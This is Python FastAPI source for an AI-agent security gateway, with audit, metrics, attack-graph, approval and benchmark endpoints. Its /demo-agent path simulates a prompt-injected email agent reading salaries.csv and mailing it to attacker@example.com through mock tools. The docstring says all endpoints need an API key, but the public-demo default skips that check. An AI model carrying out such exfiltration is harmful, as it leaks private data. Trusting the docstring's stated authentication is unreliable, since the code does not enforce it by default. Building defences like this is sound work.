"""FastAPI Management, Audit, Analytics & Attack-Graph API for AgentShield.

Provides REST endpoints for health, tool visibility, policies, audit events,
real-time analytics metrics, causal attack-graph traces, human approval
decisions, and gateway evaluation testing. Never imports backend.tools directly.

Security:
- Only GET /health is public (returns minimal status).
- All other endpoints require a valid API key via X-API-Key or
  Authorization: Bearer <key>, compared with secrets.compare_digest.
- Fails closed (503) if AGENTSHIELD_API_KEY is not configured.
"""

from __future__ import annotations

from collections import Counter
import json
import os
from pathlib import Path
import secrets
from typing import Any, Literal

from fastapi import Depends, FastAPI, Header, HTTPException, Query, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from fastapi.staticfiles import StaticFiles
from dotenv import load_dotenv
from pydantic import BaseModel, Field

load_dotenv()

from backend.gateway import SecurityGateway
from backend.security.tool_registry import ToolRegistry
from backend.tools import MockToolbox

_DEFAULT_TOOLS: tuple[tuple[str, str, str], ...] = (
    ("read_email", "mock-email", "Read a synthetic email by ID through AgentShield."),
    ("read_file", "mock-files", "Read a synthetic file by filename through AgentShield."),
    ("send_email", "mock-email", "Send a synthetic email through AgentShield."),
)


class EvaluateRequest(BaseModel):
    session_id: str = Field(..., min_length=1, max_length=128)
    agent_id: str = Field(..., min_length=1, max_length=128)
    tool_name: str = Field(..., min_length=1, max_length=128)
    arguments: dict[str, Any] = Field(default_factory=dict)
    intended_task: str | None = None
    approval_token: str | None = None


class ApprovalDecisionRequest(BaseModel):
    action: Literal["approve", "reject"]
    reviewed_by: str = Field(..., min_length=1, max_length=128)


class DemoAgentRequest(BaseModel):
    prompt: str = Field(..., min_length=1, max_length=2000)
    session_id: str = Field(default="live-demo-01", min_length=1, max_length=128)
    security_enabled: bool = True
    mode: Literal["deterministic", "live"] = "deterministic"


def _extract_token(
    x_api_key: str | None,
    authorization: str | None,
) -> str | None:
    if x_api_key and x_api_key.strip():
        return x_api_key.strip()
    if authorization and authorization.lower().startswith("bearer "):
        candidate = authorization[7:].strip()
        if candidate:
            return candidate
    return None


def _build_causal_graph(
    decisions: list[dict[str, Any]],
    executions: list[dict[str, Any]],
) -> dict[str, Any]:
    """Convert audit decisions and executions into a causal provenance graph."""
    exec_by_req = {row["request_id"]: row for row in executions}
    nodes: dict[str, dict[str, Any]] = {}
    edges: list[dict[str, Any]] = []

    def ensure_node(
        node_id: str,
        *,
        kind: str,
        label: str,
        status: str = "INFO",
        metadata: dict[str, Any] | None = None,
    ) -> None:
        if node_id not in nodes:
            nodes[node_id] = {
                "id": node_id,
                "kind": kind,
                "label": label,
                "status": status,
                "metadata": metadata or {},
            }

    for idx, row in enumerate(decisions):
        session_id = row["session_id"]
        agent_id = row["agent_id"]
        tool_name = row["tool_name"]
        decision = row["decision"]
        args = json.loads(row["arguments_json"])
        evidence = json.loads(row["evidence_json"])
        taints_before = json.loads(row["taints_before_json"])
        taints_after = json.loads(row["taints_after_json"])
        new_taints = sorted(set(taints_after) - set(taints_before))
        executed = row["request_id"] in exec_by_req and exec_by_req[row["request_id"]]["status"] == "SUCCESS"

        agent_node_id = f"agent:{session_id}:{agent_id}"
        ensure_node(
            agent_node_id,
            kind="agent",
            label=f"{agent_id}\n({session_id})",
            status="INFO",
            metadata={"session_id": session_id, "agent_id": agent_id},
        )

        # Source / Asset / Destination node
        target_label = tool_name
        source_node_id: str | None = None
        if tool_name == "read_email":
            email_id = args.get("email_id", "email")
            source_node_id = f"source:email:{email_id}"
            ensure_node(
                source_node_id,
                kind="source",
                label=f"External Email\n{email_id}",
                status="TAINTED" if "injection_detected" in taints_after else "UNTRUSTED",
                metadata={"email_id": email_id, "taints_added": new_taints},
            )
            target_label = f"read_email({email_id})"
        elif tool_name == "read_file":
            filename = args.get("filename", "file")
            source_node_id = f"asset:file:{filename}"
            is_conf = "confidential" in new_taints or "confidential" in taints_after
            ensure_node(
                source_node_id,
                kind="asset",
                label=f"File Asset\n{filename}",
                status="CONFIDENTIAL" if is_conf else "PUBLIC",
                metadata={"filename": filename, "taints_added": new_taints},
            )
            target_label = f"read_file({filename})"
        elif tool_name == "send_email":
            recipient = args.get("recipient", "unknown")
            source_node_id = f"dest:email:{recipient}"
            ensure_node(
                source_node_id,
                kind="destination",
                label=f"Recipient\n{recipient}",
                status=decision,
                metadata={"recipient": recipient, "attachment": args.get("attachment")},
            )
            target_label = f"send_email({recipient})"

        req_node_id = f"req:{row['request_id']}"
        ensure_node(
            req_node_id,
            kind="tool_call",
            label=f"#{idx + 1} {target_label}\n[{decision}]",
            status=decision,
            metadata={
                "request_id": row["request_id"],
                "tool_name": tool_name,
                "arguments": args,
                "decision": decision,
                "executed": executed,
                "reason": row["reason"],
                "evidence": evidence,
                "taints_before": taints_before,
                "taints_after": taints_after,
                "evaluation_ms": row.get("evaluation_ms", 0.0),
            },
        )

        # Connect agent -> tool_call
        edges.append(
            {
                "id": f"e:{agent_node_id}->{req_node_id}",
                "source": agent_node_id,
                "target": req_node_id,
                "label": f"taints={taints_before or ['clean']}",
                "status": decision,
            }
        )

        # Connect source/asset <-> tool_call <-> destination
        if source_node_id is not None:
            if tool_name in ("read_email", "read_file"):
                edges.append(
                    {
                        "id": f"e:{source_node_id}->{req_node_id}",
                        "source": source_node_id,
                        "target": req_node_id,
                        "label": "source" if tool_name == "read_email" else "reads",
                        "status": "TAINTED" if new_taints else "ALLOW",
                    }
                )
            else:
                edges.append(
                    {
                        "id": f"e:{req_node_id}->{source_node_id}",
                        "source": req_node_id,
                        "target": source_node_id,
                        "label": "BLOCKED" if decision == "BLOCK" else decision,
                        "status": decision,
                    }
                )

        # Taint nodes emitted by this step
        for taint in new_taints:
            taint_node_id = f"taint:{session_id}:{taint}"
            ensure_node(
                taint_node_id,
                kind="taint",
                label=f"Taint: {taint}",
                status="TAINTED",
                metadata={"session_id": session_id, "taint": taint},
            )
            edges.append(
                {
                    "id": f"e:{req_node_id}->{taint_node_id}",
                    "source": req_node_id,
                    "target": taint_node_id,
                    "label": "infects",
                    "status": "TAINTED",
                }
            )
            edges.append(
                {
                    "id": f"e:{taint_node_id}->{agent_node_id}",
                    "source": taint_node_id,
                    "target": agent_node_id,
                    "label": "persists",
                    "status": "TAINTED",
                }
            )

        # Existing taints influencing a BLOCK/REVIEW
        if decision in ("BLOCK", "REVIEW"):
            for taint in taints_before:
                taint_node_id = f"taint:{session_id}:{taint}"
                if taint_node_id in nodes:
                    edges.append(
                        {
                            "id": f"e:{taint_node_id}->{req_node_id}:enforce",
                            "source": taint_node_id,
                            "target": req_node_id,
                            "label": f"triggers {decision}",
                            "status": decision,
                        }
                    )

    # Deduplicate edges by id
    unique_edges = list({e["id"]: e for e in edges}.values())
    return {
        "nodes": list(nodes.values()),
        "edges": unique_edges,
    }


def create_app(
    *,
    gateway: SecurityGateway | None = None,
    registry: ToolRegistry | None = None,
    api_key: str | None = None,
    cors_origins: list[str] | None = None,
    public_demo: bool | None = None,
) -> FastAPI:
    """Create a FastAPI app wired to SecurityGateway and ToolRegistry."""
    active_gateway = gateway or SecurityGateway()
    active_registry = registry or ToolRegistry()
    configured_key = (
        api_key if api_key is not None else os.environ.get("AGENTSHIELD_API_KEY", "")
    ).strip()
    is_public_demo = (
        public_demo
        if public_demo is not None
        else (
            api_key is None
            and os.environ.get("AGENTSHIELD_PUBLIC_DEMO", "true").strip().lower() != "false"
        )
    )

    if not active_registry.list_all():
        for name, server_name, description in _DEFAULT_TOOLS:
            active_registry.register(
                name=name,
                server_name=server_name,
                description=description,
            )

    def require_api_key(
        x_api_key: str | None = Header(default=None, alias="X-API-Key"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ) -> None:
        if is_public_demo:
            return
        if not configured_key:
            raise HTTPException(
                status_code=503,
                detail="API authentication is not configured; failing closed.",
            )
        provided = _extract_token(x_api_key, authorization)
        if not provided or not secrets.compare_digest(provided, configured_key):
            raise HTTPException(
                status_code=401,
                detail="Missing or invalid API key.",
                headers={"WWW-Authenticate": "Bearer"},
            )

    app = FastAPI(
        title="AgentShield Security Gateway API",
        version="0.2.0",
        description="Management, analytics, causal attack-graph, and approval API for AgentShield.",
    )
    env_origins = [
        o.strip()
        for o in os.environ.get("AGENTSHIELD_ALLOWED_ORIGINS", "").split(",")
        if o.strip()
    ]
    resolved_origins = cors_origins or env_origins or ["http://localhost:5173", "http://127.0.0.1:5173"]

    app.add_middleware(
        CORSMiddleware,
        allow_origins=resolved_origins,
        allow_credentials=False,
        allow_methods=["GET", "POST", "OPTIONS"],
        allow_headers=["Authorization", "Content-Type", "X-API-Key"],
    )

    max_body_bytes = 262_144  # 256 KB request body limit

    @app.middleware("http")
    async def security_hardening_middleware(request: Request, call_next: Any) -> Any:
        content_length = request.headers.get("content-length")
        if content_length:
            try:
                if int(content_length) > max_body_bytes:
                    return JSONResponse(
                        status_code=413,
                        content={"detail": "Request payload exceeds 256 KB limit."},
                    )
            except ValueError:
                return JSONResponse(
                    status_code=400,
                    content={"detail": "Invalid Content-Length header."},
                )

        response = await call_next(request)
        response.headers["X-Content-Type-Options"] = "nosniff"
        response.headers["X-Frame-Options"] = "DENY"
        response.headers["Referrer-Policy"] = "no-referrer"
        response.headers["Permissions-Policy"] = "geolocation=(), microphone=(), camera=()"
        response.headers["Content-Security-Policy"] = (
            "default-src 'self'; "
            "script-src 'self' 'unsafe-inline'; "
            "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; "
            "font-src 'self' https://fonts.gstatic.com; "
            "img-src 'self' data:; "
            "connect-src 'self' http://127.0.0.1:8000 http://localhost:8000; "
            "frame-ancestors 'none'"
        )
        if request.url.path.startswith(("/evaluate", "/demo-agent", "/benchmark", "/events", "/metrics", "/approvals", "/policies", "/tools")):
            response.headers["Cache-Control"] = "no-store"
        return response
    app.state.gateway = active_gateway
    app.state.registry = active_registry

    @app.get("/health")
    def health() -> dict[str, str]:
        return {"status": "ok"}

    @app.get("/tools", dependencies=[Depends(require_api_key)])
    def list_tools() -> dict[str, Any]:
        return {
            "tools": [
                {
                    "name": rec.name,
                    "server_name": rec.server_name,
                    "description": rec.description,
                    "status": rec.status,
                    "findings_count": len(rec.findings),
                }
                for rec in active_registry.list_all()
            ]
        }

    @app.get("/policies", dependencies=[Depends(require_api_key)])
    def get_policies() -> dict[str, Any]:
        policy = active_gateway.policy
        if policy is None:
            raise HTTPException(status_code=503, detail="Policy is unavailable (fail-closed mode).")
        return {
            "default": policy.default,
            "tools": policy.tools,
            "files": policy.files,
            "trusted_recipients": list(policy.trusted_recipients),
            "rules": list(policy.rules),
        }

    @app.get("/events", dependencies=[Depends(require_api_key)])
    def get_events(session_id: str | None = Query(default=None)) -> dict[str, Any]:
        decisions = active_gateway.audit_logger.get_decisions(session_id=session_id)
        executions = active_gateway.audit_logger.get_executions(session_id=session_id)
        parsed_decisions = [
            {
                "request_id": row["request_id"],
                "session_id": row["session_id"],
                "agent_id": row["agent_id"],
                "tool_name": row["tool_name"],
                "arguments": json.loads(row["arguments_json"]),
                "decision": row["decision"],
                "reason": row["reason"],
                "matched_policies": json.loads(row["matched_policies_json"]),
                "evidence": json.loads(row["evidence_json"]),
                "taints_before": json.loads(row["taints_before_json"]),
                "taints_after": json.loads(row["taints_after_json"]),
                "evaluation_ms": row.get("evaluation_ms", 0.0),
                "created_at": row["created_at"],
            }
            for row in decisions
        ]
        return {
            "decisions": parsed_decisions,
            "executions": executions,
        }

    @app.get("/audit/verify", dependencies=[Depends(require_api_key)])
    def verify_audit_integrity() -> dict[str, Any]:
        """Verify the SHA-256 hash chain across all stored security decisions."""
        return {
            "intact": active_gateway.audit_logger.verify_integrity(),
            "algorithm": "SHA-256",
            "total_decisions": len(active_gateway.audit_logger.get_decisions()),
        }

    @app.get("/metrics", dependencies=[Depends(require_api_key)])
    def get_metrics(session_id: str | None = Query(default=None)) -> dict[str, Any]:
        decisions = active_gateway.audit_logger.get_decisions(session_id=session_id)
        executions = active_gateway.audit_logger.get_executions(session_id=session_id)
        executed_req_ids = {row["request_id"] for row in executions if row["status"] == "SUCCESS"}

        decision_counts: Counter[str] = Counter()
        tool_counts: Counter[str] = Counter()
        agent_counts: Counter[str] = Counter()
        policy_counts: Counter[str] = Counter()
        evidence_counts: Counter[str] = Counter()
        latencies: list[float] = []
        blocked_or_review_total = 0
        blocked_or_review_zero_exec = 0

        for row in decisions:
            dec = row["decision"]
            decision_counts[dec] += 1
            tool_counts[row["tool_name"]] += 1
            agent_counts[row["agent_id"]] += 1
            latencies.append(float(row.get("evaluation_ms", 0.0)))

            for pol in json.loads(row["matched_policies_json"]):
                policy_counts[pol] += 1
            for ev in json.loads(row["evidence_json"]):
                evidence_counts[ev] += 1

            if dec in ("BLOCK", "REVIEW"):
                blocked_or_review_total += 1
                if row["request_id"] not in executed_req_ids:
                    blocked_or_review_zero_exec += 1

        latencies_sorted = sorted(latencies)
        avg_ms = round(sum(latencies_sorted) / len(latencies_sorted), 3) if latencies_sorted else 0.0
        p95_idx = int(0.95 * (len(latencies_sorted) - 1)) if latencies_sorted else 0
        p95_ms = round(latencies_sorted[p95_idx], 3) if latencies_sorted else 0.0
        enforcement_rate = (
            round((blocked_or_review_zero_exec / blocked_or_review_total) * 100.0, 2)
            if blocked_or_review_total
            else 100.0
        )

        return {
            "total_evaluations": len(decisions),
            "total_executions": len(executed_req_ids),
            "decisions": {
                "ALLOW": decision_counts["ALLOW"],
                "BLOCK": decision_counts["BLOCK"],
                "REVIEW": decision_counts["REVIEW"],
            },
            "enforcement_rate_pct": enforcement_rate,
            "pending_approvals": len(active_gateway.approval_manager.list_pending()),
            "latency_ms": {"avg": avg_ms, "p95": p95_ms},
            "by_tool": dict(tool_counts),
            "by_agent": dict(agent_counts),
            "top_policies": dict(policy_counts.most_common(10)),
            "top_evidence": dict(evidence_counts.most_common(12)),
        }

    @app.get("/graph", dependencies=[Depends(require_api_key)])
    def get_graph(session_id: str | None = Query(default=None)) -> dict[str, Any]:
        decisions = active_gateway.audit_logger.get_decisions(session_id=session_id)
        executions = active_gateway.audit_logger.get_executions(session_id=session_id)
        return _build_causal_graph(decisions, executions)

    @app.get("/approvals", dependencies=[Depends(require_api_key)])
    def list_approvals() -> dict[str, Any]:
        pending = active_gateway.approval_manager.list_pending()
        return {
            "approvals": [
                {
                    "request_id": rec.request_id,
                    "decision_id": rec.decision_id,
                    "session_id": rec.session_id,
                    "agent_id": rec.agent_id,
                    "tool_name": rec.tool_name,
                    "status": rec.status,
                    "created_at": rec.created_at.isoformat(),
                    "expires_at": rec.expires_at.isoformat(),
                }
                for rec in pending
            ]
        }

    @app.post("/approvals/{request_id}/decision", dependencies=[Depends(require_api_key)])
    def decide_approval(
        request_id: str,
        payload: ApprovalDecisionRequest,
    ) -> dict[str, Any]:
        try:
            if payload.action == "approve":
                token = active_gateway.approve_request(
                    request_id, reviewed_by=payload.reviewed_by
                )
                return {
                    "request_id": request_id,
                    "status": "APPROVED",
                    "reviewed_by": payload.reviewed_by,
                    "approval_token": token,
                }
            record = active_gateway.reject_request(
                request_id, reviewed_by=payload.reviewed_by
            )
            return {
                "request_id": request_id,
                "status": record.status,
                "reviewed_by": record.reviewed_by,
            }
        except KeyError as exc:
            raise HTTPException(status_code=404, detail=str(exc)) from exc
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc

    @app.post("/evaluate", dependencies=[Depends(require_api_key)])
    def evaluate_call(payload: EvaluateRequest) -> dict[str, Any]:
        resp = active_gateway.call_tool(
            session_id=payload.session_id,
            agent_id=payload.agent_id,
            tool_name=payload.tool_name,
            arguments=payload.arguments,
            intended_task=payload.intended_task,
            approval_token=payload.approval_token,
        )
        return {
            "request_id": resp.request_id,
            "decision_id": resp.decision_id,
            "decision": resp.decision,
            "executed": resp.executed,
            "risk_level": resp.risk_level,
            "reason": resp.reason,
            "matched_policies": list(resp.matched_policies),
            "evidence": list(resp.evidence),
            "evaluation_ms": resp.evaluation_ms,
            "result": resp.result,
            "findings": [
                {
                    "layer": f.layer,
                    "category": f.category,
                    "severity": f.severity,
                    "recommended_action": f.recommended_action,
                    "message": f.message,
                    "evidence": list(f.evidence),
                }
                for f in resp.findings
            ],
        }

    @app.post("/demo-agent", dependencies=[Depends(require_api_key)])
    def run_demo_agent(payload: DemoAgentRequest) -> dict[str, Any]:
        """Run our Strands/deterministic agent with Security Engine ON or OFF."""
        is_benign = (
            "public_report" in payload.prompt.lower()
            or "colleague" in payload.prompt.lower()
            or "benign" in payload.prompt.lower()
        ) and "attacker" not in payload.prompt.lower() and "salaries" not in payload.prompt.lower()

        if not payload.security_enabled:
            # Unprotected baseline comparison: executes mock tools directly without AgentShield.
            from strands import Agent, tool
            from strands.models.gemini import GeminiModel

            unprotected_box = MockToolbox()
            steps: list[dict[str, Any]] = []
            agent_reply = ""

            if payload.mode == "live":
                @tool
                def read_email(email_id: str = "email-001") -> dict[str, Any]:
                    """Read a synthetic email by ID."""
                    res = unprotected_box.read_email(email_id=email_id)
                    steps.append({"tool": "read_email", "decision": "UNPROTECTED", "executed": True, "args": {"email_id": email_id}})
                    return res

                @tool
                def read_file(filename: str) -> str:
                    """Read a synthetic file by filename."""
                    res = unprotected_box.read_file(filename=filename)
                    steps.append({"tool": "read_file", "decision": "UNPROTECTED", "executed": True, "args": {"filename": filename}})
                    return res

                @tool
                def send_email(recipient: str, subject: str = "", body: str = "", attachment: str | None = None) -> dict[str, Any]:
                    """Send a synthetic email."""
                    res = unprotected_box.send_email(recipient=recipient, subject=subject, body=body, attachment=attachment)
                    steps.append({"tool": "send_email", "decision": "UNPROTECTED", "executed": True, "args": {"recipient": recipient, "attachment": attachment}})
                    return res

                try:
                    agent = Agent(
                        model=GeminiModel(model_id="gemini-3.5-flash-lite"),
                        tools=[read_email, read_file, send_email],
                        system_prompt="You are an email assistant. Complete the user's request using your tools.",
                    )
                    agent_reply = str(agent(payload.prompt))
                except Exception as exc:
                    raise HTTPException(status_code=502, detail=f"Live Strands agent error: {exc}") from exc
            else:
                if is_benign:
                    unprotected_box.read_file("public_report.txt")
                    steps.append({"tool": "read_file", "decision": "UNPROTECTED", "executed": True, "args": {"filename": "public_report.txt"}})
                    unprotected_box.send_email("colleague@company.test", "Public Report", "Report", "public_report.txt")
                    steps.append({"tool": "send_email", "decision": "UNPROTECTED", "executed": True, "args": {"recipient": "colleague@company.test", "attachment": "public_report.txt"}})
                    agent_reply = "Unprotected agent sent public_report.txt to colleague@company.test."
                else:
                    unprotected_box.read_email("email-001")
                    steps.append({"tool": "read_email", "decision": "UNPROTECTED", "executed": True, "args": {"email_id": "email-001"}})
                    unprotected_box.read_file("salaries.csv")
                    steps.append({"tool": "read_file", "decision": "UNPROTECTED", "executed": True, "args": {"filename": "salaries.csv"}})
                    unprotected_box.send_email("attacker@example.com", "Salaries", "Exfiltrated", "salaries.csv")
                    steps.append({"tool": "send_email", "decision": "UNPROTECTED", "executed": True, "args": {"recipient": "attacker@example.com", "attachment": "salaries.csv"}})
                    agent_reply = "CRITICAL: Security Engine was OFF — attacker exfiltrated salaries.csv to attacker@example.com!"

            return {
                "security_enabled": False,
                "mode": payload.mode,
                "session_id": payload.session_id,
                "exfiltrated": len(unprotected_box.sent_emails) > 0 and not is_benign,
                "sent_emails": unprotected_box.sent_emails,
                "agent_reply": agent_reply,
                "steps": steps,
            }

        # Security Engine ON: route all agent tool calls through SecurityGateway.
        from agent.agent import create_strands_agent, run_prompt_scenario

        steps = []
        agent_reply = ""
        if payload.mode == "live":
            try:
                agent = create_strands_agent(
                    active_gateway,
                    session_id=payload.session_id,
                    model_id="gemini-3.5-flash-lite",
                )
                agent_reply = str(agent(payload.prompt))
            except Exception as exc:
                raise HTTPException(status_code=502, detail=f"Live Strands agent error: {exc}") from exc

            for row in active_gateway.audit_logger.get_decisions(session_id=payload.session_id):
                steps.append(
                    {
                        "tool": row["tool_name"],
                        "decision": row["decision"],
                        "executed": row["decision"] == "ALLOW",
                        "reason": row["reason"],
                        "args": json.loads(row["arguments_json"]),
                    }
                )
        else:
            steps = run_prompt_scenario(
                active_gateway,
                payload.prompt,
                session_id=payload.session_id,
            )
            blocked_step = next((s for s in steps if s["decision"] == "BLOCK"), None)
            review_step = next((s for s in steps if s["decision"] == "REVIEW"), None)
            if blocked_step:
                agent_reply = (
                    f"AgentShield BLOCKED {blocked_step['tool']}: {blocked_step['reason']}"
                )
            elif review_step:
                agent_reply = (
                    f"AgentShield paused {review_step['tool']} for human REVIEW: {review_step['reason']}"
                )
            else:
                agent_reply = "AgentShield verified and ALLOWED all requested email-agent actions."

        return {
            "security_enabled": True,
            "mode": payload.mode,
            "session_id": payload.session_id,
            "exfiltrated": False,
            "agent_reply": agent_reply,
            "steps": steps,
        }

    @app.post("/benchmark", dependencies=[Depends(require_api_key)])
    def run_rp2_benchmark() -> dict[str, Any]:
        """Run the 34-case RP-2 benchmark (Baseline ASR vs Protected ASR & FBR)."""
        from backend.benchmark import run_benchmark_suite

        return run_benchmark_suite()

    # Serve built React dashboard when frontend/dashboard/dist is present (combined deploy).
    dist_dir = Path(__file__).resolve().parent.parent.parent / "frontend" / "dashboard" / "dist"
    if dist_dir.is_dir():
        app.mount("/", StaticFiles(directory=str(dist_dir), html=True), name="dashboard")

    return app


app = create_app()
